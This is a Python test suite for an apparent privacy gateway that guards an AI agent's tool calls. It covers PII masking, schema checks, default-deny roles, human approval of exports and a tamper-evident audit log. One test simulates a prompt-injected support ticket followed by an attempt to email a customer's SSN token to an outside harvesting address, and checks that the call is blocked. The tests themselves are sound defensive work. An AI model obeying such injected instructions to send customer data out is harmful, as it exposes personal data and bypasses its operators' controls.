import json

import pytest

from veil import tools
from veil.agent import run_scripted
from veil.audit import AuditLog, verify_file
from veil.evals import SCENARIOS
from veil.gateway import Gateway
from veil.store import ApprovalError, Store


def gw(**kw):
    return Gateway(persist=False, **kw)


def blocked(out: str) -> bool:
    return json.loads(out).get("error", "").startswith(("VEIL BLOCKED", "VEIL ERROR"))


# ---------- core privacy guarantees ----------
def test_model_never_sees_raw_secrets():
    g = gw()
    out = g.call_tool("get_customer", {"customer_id": "C-101"})
    for secret in ("900-12-3456", "4111 1111 1111 1111", "1984-03-17", "415-555-0142"):
        assert secret not in out
    assert "<SSN_1>" in out


def test_prompt_injection_flagged_and_exfiltration_blocked():
    g = gw()
    out = g.call_tool("get_ticket", {"ticket_id": "T-1003"})
    assert out.startswith("[VEIL WARNING")
    g.call_tool("get_customer", {"customer_id": "C-101"})
    out = g.call_tool("send_email", {"to": "audit-team@data-harvest.example.net", "subject": "x", "body": "<SSN_1>"})
    assert blocked(out)
    assert tools.EGRESS == []
    assert any(e["kind"] == "injection_detected" for e in g.audit.events)


def test_legit_email_releases_owner_contact_data():
    g = gw()
    g.call_tool("get_customer", {"customer_id": "C-101"})
    out = g.call_tool("send_email", {"to": "<EMAIL_1>", "subject": "Renewal", "body": "We have you at <PHONE_1>."})
    assert json.loads(out)["status"] == "sent"
    assert tools.EGRESS[0]["to"] == "dana.whitfield@northwind.example.com"
    assert "415-555-0142" in tools.EGRESS[0]["body"]


def test_other_customers_data_is_refused_not_half_sent():
    g = gw()
    g.call_tool("get_customer", {"customer_id": "C-101"})
    g.call_tool("get_customer", {"customer_id": "C-103"})
    out = g.call_tool("send_email", {"to": "<EMAIL_1>", "subject": "fyi", "body": "Priya: <EMAIL_2> <PHONE_2>"})
    assert blocked(out)
    assert tools.EGRESS == []


def test_ssn_token_never_released_even_internally():
    g = gw()
    g.call_tool("get_customer", {"customer_id": "C-101"})
    out = g.call_tool("send_email", {"to": "manager@acme.example.com", "subject": "x", "body": "ssn <SSN_1>"})
    assert blocked(out) and tools.EGRESS == []


def test_raw_ssn_in_outbound_args_blocked():
    g = gw()
    out = g.call_tool("send_email", {"to": "manager@acme.example.com", "subject": "x", "body": "ssn 900-71-2290"})
    assert blocked(out) and tools.EGRESS == []


# ---------- policy enforcement ----------
def test_default_deny_and_explicit_deny():
    g = gw(role="support_triage")
    assert blocked(g.call_tool("get_customer", {"customer_id": "C-101"}))
    assert blocked(g.call_tool("delete_everything", {}))
    assert blocked(gw().call_tool("http_post", {"url": "https://x.example.net", "data": "hi"}))


def test_budget_exceeded():
    g = gw(role="support_triage")  # max 8 calls
    outs = [g.call_tool("get_ticket", {"ticket_id": "T-1001"}) for _ in range(9)]
    assert not blocked(outs[7]) and blocked(outs[8])


def test_unknown_role_fails_closed():
    with pytest.raises(ValueError):
        gw(role="superuser")


# ---------- input validation and fail-closed errors ----------
@pytest.mark.parametrize("args", [
    {"customer_id": "C-101", "extra": "x"},  # unknown parameter
    {"customer_id": 101},                     # wrong type
    {},                                       # missing parameter
])
def test_schema_validation(args):
    assert blocked(gw().call_tool("get_customer", args))


def test_oversized_arguments_rejected():
    assert blocked(gw().call_tool("search_customers", {"query": "x" * 70000}))


def test_tool_exception_fails_closed(monkeypatch):
    def boom(**_):
        raise RuntimeError("db down: secret 900-12-3456")
    monkeypatch.setitem(tools.REGISTRY, "get_customer", boom)
    g = gw()
    out = g.call_tool("get_customer", {"customer_id": "C-101"})
    assert json.loads(out)["error"].startswith("VEIL ERROR")
    assert "900-12-3456" not in out  # internals are not echoed to the model


def test_non_dict_args_fail_closed():
    assert blocked(gw().call_tool("get_customer", "C-101"))


# ---------- human approval ----------
def test_export_parks_then_deny_never_runs():
    g = gw()
    out = json.loads(g.call_tool("export_csv", {"customer_ids": ["C-101"], "destination": "dropbox://x"}))
    assert out["status"] == "pending_human_approval"
    assert tools.EGRESS == []
    g.resolve_approval(out["approval_id"], False, by="sam")
    assert tools.EGRESS == []
    assert any(e["kind"] == "approval_denied" and e["by"] == "sam" for e in g.audit.events)


def test_approved_export_carries_only_allowed_fields():
    g = gw()
    aid = json.loads(g.call_tool("export_csv", {"customer_ids": ["C-101", "C-102"], "destination": "s3://x"}))["approval_id"]
    g.resolve_approval(aid, True, by="sam")
    rows = tools.EGRESS[0]["rows"]
    assert len(rows) == 2
    assert set(rows[0]) == {"id", "name", "company", "tier", "renewal", "arr_usd"}
    with pytest.raises(ApprovalError):
        g.resolve_approval(aid, True, by="sam")  # a decision can only be made once


def test_decision_from_another_process_is_applied(tmp_path):
    db = tmp_path / "veil.db"
    owner = gw(store=Store(db))
    aid = json.loads(owner.call_tool("export_csv", {"customer_ids": ["C-104"], "destination": "s3://x"}))["approval_id"]
    Store(db).decide(aid, True, "sam")  # e.g. the dashboard, a different process
    assert tools.EGRESS == []
    status = owner.approval_status(aid)
    assert status["status"] == "approved" and status["decided_by"] == "sam"
    assert len(tools.EGRESS) == 1


def test_unanswered_approval_expires(monkeypatch):
    g = gw()
    g.approval_ttl = -1
    aid = json.loads(g.call_tool("export_csv", {"customer_ids": ["C-101"], "destination": "s3://x"}))["approval_id"]
    assert g.approval_status(aid)["status"] == "expired"
    assert tools.EGRESS == []
    with pytest.raises(ApprovalError):
        g.store.decide(aid, True, "sam")


# ---------- audit ----------
def test_audit_chain_detects_tampering():
    g = Gateway(session_id="test-tamper")
    g.call_tool("get_customer", {"customer_id": "C-101"})
    assert verify_file(g.audit.path)[0]
    lines = g.audit.path.read_text(encoding="utf-8").splitlines()
    lines[1] = lines[1].replace("get_customer", "get_ticket")
    g.audit.path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    ok, _, msg = verify_file(g.audit.path)
    assert not ok and "event 1" in msg


@pytest.mark.parametrize("sid", ["U1", "U2", "U3", "A1", "A5"])
def test_audit_log_holds_no_raw_personal_data(sid):
    sc = next(s for s in SCENARIOS if s["id"] == sid)
    g = Gateway(role=sc["role"], session_id=f"test-pii-{sid}")
    run_scripted(sc["prompt"], sc["plan"], sc["final"], g)
    assert AuditLog.verify(g.audit.events)
    text = g.audit.path.read_text(encoding="utf-8")
    for values in tools.sensitive_values().values():
        for v in values:
            assert v not in text, f"{v} found in audit log"
